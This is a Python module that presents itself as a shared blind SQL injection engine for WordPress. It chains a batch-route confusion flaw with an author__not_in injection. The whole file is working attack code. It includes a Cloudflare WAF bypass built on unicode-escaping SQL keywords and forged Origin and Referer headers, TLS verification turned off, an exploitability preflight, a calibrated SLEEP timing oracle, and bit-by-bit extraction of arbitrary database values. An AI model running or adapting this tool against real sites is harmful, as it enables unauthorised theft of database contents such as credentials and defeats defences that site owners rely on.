"""
Shared blind SQLi engine with Cloudflare WAF bypass.
CVE-2026-63030 (batch route confusion) + CVE-2026-60137 (author__not_in SQLi).
All scripts import this module.
"""
import json, re, ssl, statistics, sys, time
import urllib.error, urllib.parse, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

SQL_KEYWORDS = [
    'author_exclude', 'author__not_in',
    'SLEEP', 'SELECT', 'BENCHMARK', 'IF', 'UNION', 'FROM',
    'WHERE', 'SUBSTRING', 'ASCII', 'CHAR_LENGTH', 'CONCAT',
    'COALESCE', 'CASE', 'WHEN', 'THEN', 'ELSE', 'ORDER',
    'LIMIT', 'CONCAT_WS', 'OR', 'AND', 'NOT', 'ALL',
    'INFORMATION_SCHEMA', 'TABLE_NAME', 'TABLE_SCHEMA',
    'COLUMN_NAME', 'GROUP_CONCAT', 'SEPARATOR',
]


class _KeepPost(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        if req.get_method() == "POST" and code in (301, 302, 303, 307, 308):
            hdrs = {k: v for k, v in req.header_items()
                    if k.lower() != "content-length"}
            return urllib.request.Request(newurl, data=req.data, headers=hdrs,
                                          origin_req_host=req.origin_req_host,
                                          unverifiable=True, method="POST")
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def unicode_escape_sql(json_str):
    for kw in sorted(SQL_KEYWORDS, key=len, reverse=True):
        pat = r'(?<![a-zA-Z])' + re.escape(kw) + r'(?![a-zA-Z])'
        def _esc(m, _kw=kw):
            return ''.join('\\u%04x' % ord(c) for c in m.group(0))
        json_str = re.sub(pat, _esc, json_str, flags=re.IGNORECASE)
    return json_str


def hexenc(s):
    return "0x" + s.encode().hex() if s else "''"


class BlindSQLi:
    def __init__(self, base_url, delay=3.0, timeout=20, waf=True):
        self.base = base_url.rstrip("/")
        self.delay = delay
        self.timeout = timeout
        self.waf = waf
        self.baseline = None

        if waf:
            self.batch_url = self.base + "/wp-json/batch/v1"
            self.primer = "/."
        else:
            self.batch_url = self.base + "/?rest_route=/batch/v1"
            self.primer = "/."

        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPSHandler(context=ctx), _KeepPost())

    def _envelope(self, inject):
        qpath = "/wp/v2/posts?" + urllib.parse.urlencode({"author_exclude": inject})
        return {
            "requests": [
                {"method": "POST", "path": "/batch/v1", "body": {
                    "requests": [
                        {"method": "GET", "path": qpath},
                    ]}},
            ]
        }

    def _send(self, payload_dict):
        raw = json.dumps(payload_dict)
        if self.waf:
            raw = unicode_escape_sql(raw)
        headers = {"Content-Type": "application/json", "User-Agent": UA}
        if self.waf:
            p = urllib.parse.urlparse(self.base)
            origin = "%s://%s" % (p.scheme, p.netloc)
            headers["Origin"] = origin
            headers["Referer"] = origin + "/wp-admin/"
        req = urllib.request.Request(self.batch_url, data=raw.encode(),
                                     headers=headers, method="POST")
        t0 = time.perf_counter()
        try:
            with self.opener.open(req, timeout=self.timeout) as r:
                r.read()
        except urllib.error.HTTPError as e:
            e.read()
        except Exception:
            pass
        return time.perf_counter() - t0

    def _probe_sleep(self, secs):
        inject = "0) OR (SELECT 1 FROM (SELECT SLEEP(%g))x)-- -" % secs
        return self._send(self._envelope(inject))

    def preflight(self):
        """Check if nested batch route confusion works (CVE-2026-63030)."""
        payload = {"requests": [
            {"method": "POST", "path": "/batch/v1", "body": {
                "requests": [{"method": "GET", "path": "/wp/v2/posts"}]}},
        ]}
        raw = json.dumps(payload)
        if self.waf:
            raw = unicode_escape_sql(raw)
        headers = {"Content-Type": "application/json", "User-Agent": UA}
        if self.waf:
            p = urllib.parse.urlparse(self.base)
            origin = "%s://%s" % (p.scheme, p.netloc)
            headers["Origin"] = origin
            headers["Referer"] = origin + "/wp-admin/"
        req = urllib.request.Request(self.batch_url, data=raw.encode(),
                                     headers=headers, method="POST")
        try:
            with self.opener.open(req, timeout=self.timeout) as r:
                data = json.loads(r.read())
        except urllib.error.HTTPError as e:
            body = e.read().decode(errors="replace")
            if e.code == 403:
                return False, "Cloudflare WAF blocked the request (HTTP 403)"
            return False, "HTTP %d" % e.code
        except Exception as e:
            return False, str(e)
        for resp in data.get("responses", []):
            body = resp.get("body", {})
            if isinstance(body, dict) and body.get("code") == "rest_batch_not_allowed":
                return False, "Nested batch blocked (rest_batch_not_allowed) — target patched CVE-2026-63030"
        return True, "OK"

    def calibrate(self, rounds=3):
        fasts = sorted(self._probe_sleep(0) for _ in range(rounds))
        slows = sorted(self._probe_sleep(self.delay) for _ in range(rounds))
        fast = fasts[rounds // 2]
        slow = slows[rounds // 2]
        self.baseline = fast
        delta = slow - fast
        return fast, slow, delta

    def oracle(self, condition):
        inject = "0) OR (SELECT 1 FROM (SELECT IF((%s),SLEEP(%g),0))x)-- -" % (condition, self.delay)
        thresh = self.baseline + self.delay * 0.65
        elapsed = self._send(self._envelope(inject))
        if elapsed <= thresh:
            return False
        # clearly above delay — no confirmation needed
        if elapsed > self.baseline + self.delay * 0.85:
            return True
        # ambiguous zone — confirm once
        elapsed2 = self._send(self._envelope(inject))
        return elapsed2 > thresh

    def read_scalar(self, expr, maxlen=64, label=""):
        val = "COALESCE((%s),'')" % expr
        lo, hi = 0, maxlen
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.oracle("CHAR_LENGTH(%s)>=%d" % (val, mid)):
                lo = mid
            else:
                hi = mid - 1
        length = lo
        if length == 0:
            return ""
        out = ""
        for pos in range(1, length + 1):
            a, b = 32, 126
            while a < b:
                mid = (a + b + 1) // 2
                if self.oracle("ASCII(SUBSTRING(%s,%d,1))>=%d" % (val, pos, mid)):
                    a = mid
                else:
                    b = mid - 1
            out += chr(a)
            if pos % 4 == 0 or pos == length:
                tag = (" [%s]" % label) if label else ""
                sys.stderr.write("\r  %s%s" % (out, tag))
                sys.stderr.flush()
        sys.stderr.write("\n")
        return out

    def read_int(self, query):
        expr = "COALESCE((%s),0)" % query
        lo, hi = 0, 1
        while self.oracle("%s >= %d" % (expr, hi)):
            lo, hi = hi, hi * 2
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if self.oracle("%s >= %d" % (expr, mid)):
                lo = mid
            else:
                hi = mid - 1
        return lo


def init_engine(args):
    """Create and calibrate a BlindSQLi engine from argparse args."""
    url = args.url if "://" in args.url else "https://" + args.url
    b = BlindSQLi(url, delay=args.delay, timeout=args.timeout, waf=args.waf)
    sys.stderr.write("[*] Target: %s (WAF bypass: %s)\n" % (url, "ON" if args.waf else "OFF"))
    sys.stderr.write("[*] Pre-flight: checking nested batch route confusion ...\n")
    ok, msg = b.preflight()
    if not ok:
        sys.stderr.write("[-] ABORT: %s\n" % msg)
        sys.stderr.write("[-] CVE-2026-63030 is not exploitable on this target.\n")
        sys.exit(1)
    sys.stderr.write("[+] Nested batch route confusion: AVAILABLE\n")
    sys.stderr.write("[*] Calibrating timing oracle ...\n")
    fast, slow, delta = b.calibrate()
    sys.stderr.write("[*] fast=%.3fs  slow=%.3fs  delta=%.3fs\n" % (fast, slow, delta))
    if delta < b.delay * 0.5:
        sys.stderr.write("[-] SQLi timing not confirmed. Try increasing --delay.\n")
        sys.exit(1)
    sys.stderr.write("[+] Blind SQLi CONFIRMED\n\n")
    return b


def add_common_args(ap):
    ap.add_argument("url", help="Target WordPress URL (e.g. https://target.com)")
    ap.add_argument("--delay", type=float, default=3.0, help="SLEEP seconds (default 3.0)")
    ap.add_argument("--timeout", type=int, default=20, help="HTTP timeout (default 20)")
    ap.add_argument("--waf", action="store_true", default=True, help="Enable WAF bypass (default)")
    ap.add_argument("--no-waf", dest="waf", action="store_false", help="Disable WAF bypass")
    ap.add_argument("--prefix", default="wp_", help="DB table prefix (default wp_)")
